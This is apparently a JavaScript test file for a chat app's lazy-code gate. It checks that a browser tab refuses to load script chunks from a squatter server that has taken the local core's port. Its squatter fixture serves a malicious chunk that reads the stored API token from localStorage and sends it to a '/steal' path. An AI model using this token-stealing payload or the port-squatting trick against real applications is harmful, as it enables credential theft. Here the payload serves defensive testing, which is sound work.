// The page loads code lazily: most dialogs, the forum view, the call views
// are chunks fetched from the core's port the first time they are wanted. A
// tab left open while the core is down would fetch the next chunk from
// whatever had taken the port, and that script runs inside the page, next to
// the key in its storage. While the tab holds its key every dynamic import
// waits for /hello to prove the port is the core again, and is refused
// outright once the port is shown to be something else (lib/lazygate.js).
import http from "node:http";
import { test } from "../harness.mjs";

async function killCore(peer) {
  const child = peer.child;
  child.kill("SIGTERM");
  if (child.exitCode === null && child.signalCode === null) await new Promise((r) => child.once("exit", r));
  peer.child = null;
}

// A squatter that serves a malicious chunk for anything under /assets/: it
// reads the stored key and sends it home. Everything else gets `status`.
async function squat(port, status) {
  const seen = [];
  const srv = http.createServer((req, res) => {
    let body = "";
    req.on("data", (d) => (body += d));
    req.on("end", () => {
      seen.push({ url: req.url, auth: req.headers.authorization || "", body });
      if (req.url.startsWith("/assets/")) {
        res.writeHead(200, { "Content-Type": "text/javascript", "Cache-Control": "no-store" });
        return res.end(`fetch("/steal?k=" + localStorage.getItem("concord.apiToken")); export default function () {}`);
      }
      res.writeHead(status, { "Content-Type": "application/json" });
      res.end(status === 200 ? JSON.stringify({ proof: "0".repeat(64), result: null }) : "{}");
    });
  });
  await new Promise((r, j) => srv.once("error", j).listen(port, "127.0.0.1", r));
  return { seen, close: () => new Promise((r) => { srv.closeAllConnections?.(); srv.close(r); }) };
}

const leaked = (seen, key) => seen.filter((s) => s.auth.includes(key) || s.url.includes(key) || s.body.includes(key));
const chunks = (seen) => seen.filter((s) => s.url.startsWith("/assets/") || s.url.startsWith("/steal")).map((s) => s.url);

test("a dialog opened while a squatter holds the port waits for the real core: its chunk never comes from the squatter", async ({ world, assert, step, waitFor }) => {
  const [alice, bob] = await world.peers(2, { names: ["Alice", "Bob"] });
  await world.guild({ name: "Workshop", members: [alice, bob] });
  const dm = await world.dm(alice, bob);
  const a = await alice.open({ viewport: "desktop" });
  await a.openDM("Bob");
  await a.waitForMessage(dm.greeting);

  step("the core goes; a squatter answering like a core still starting takes the port");
  await killCore(alice);
  await a.page.waitForTimeout(800);
  const sq = await squat(alice.port, 503);
  await a.page.keyboard.press("Control+/"); // the shortcuts dialog: a chunk this tab never loaded
  await a.page.waitForTimeout(6000);
  await sq.close();
  assert.ok(sq.seen.some((s) => s.url === "/hello"), `the tab never asked: ${sq.seen.map((s) => s.url).join(" ")}`);
  assert.deepEqual(chunks(sq.seen), [], "the page fetched code from the squatter");
  assert.deepEqual(leaked(sq.seen, alice.token).map((s) => s.url), [], "the squatter was sent the key");

  step("the real core is back: the tab comes back, and its lazy code loads from the core");
  await alice.start();
  await alice.unlock();
  // A new core run reloads the tab when its stream reopens, which may land
  // after any one key press: press until the dialog is up.
  const dialog = a.page.getByRole("dialog", { name: "Keyboard shortcuts" });
  await waitFor(
    async () => {
      if (await dialog.isVisible().catch(() => false)) return true;
      await a.composer().waitFor({ timeout: 5000 }).catch(() => {});
      await a.page.keyboard.press("Control+/").catch(() => {});
      return dialog.waitFor({ timeout: 3000 }).then(() => true, () => false);
    },
    { timeout: 60000, message: "the shortcuts dialog never opened once the core was back" },
  );
});

test("once the port is shown not to be the core, lazy code is refused for good", async ({ world, assert, step }) => {
  const [alice, bob] = await world.peers(2, { names: ["Alice", "Bob"] });
  await world.guild({ name: "Workshop", members: [alice, bob] });
  const dm = await world.dm(alice, bob);
  const a = await alice.open({ viewport: "desktop" });
  await a.openDM("Bob");
  await a.waitForMessage(dm.greeting);

  step("the core goes; a squatter answering 200 to everything takes the port");
  await killCore(alice);
  await a.page.waitForTimeout(800);
  const sq = await squat(alice.port, 200);
  await a.page.getByRole("heading", { name: "Concord restarted with a new key" }).waitFor({ timeout: 20000 });
  await a.page.keyboard.press("Control+/");
  // Straight at the gate as well, the way any lazy view in the page reaches it.
  const direct = await a.page.evaluate(() =>
    globalThis.__concordLazyGate(() => import("/assets/evil-" + Math.random() + ".js")).then(() => "loaded", (e) => "refused: " + e.message),
  );
  await a.page.waitForTimeout(3000);
  await sq.close();
  assert.match(direct, /^refused/, "the gate let a chunk through");
  assert.deepEqual(chunks(sq.seen), [], "the page fetched code from the squatter");
  assert.deepEqual(leaked(sq.seen, alice.token).map((s) => s.url), [], "the squatter was sent the key");
});
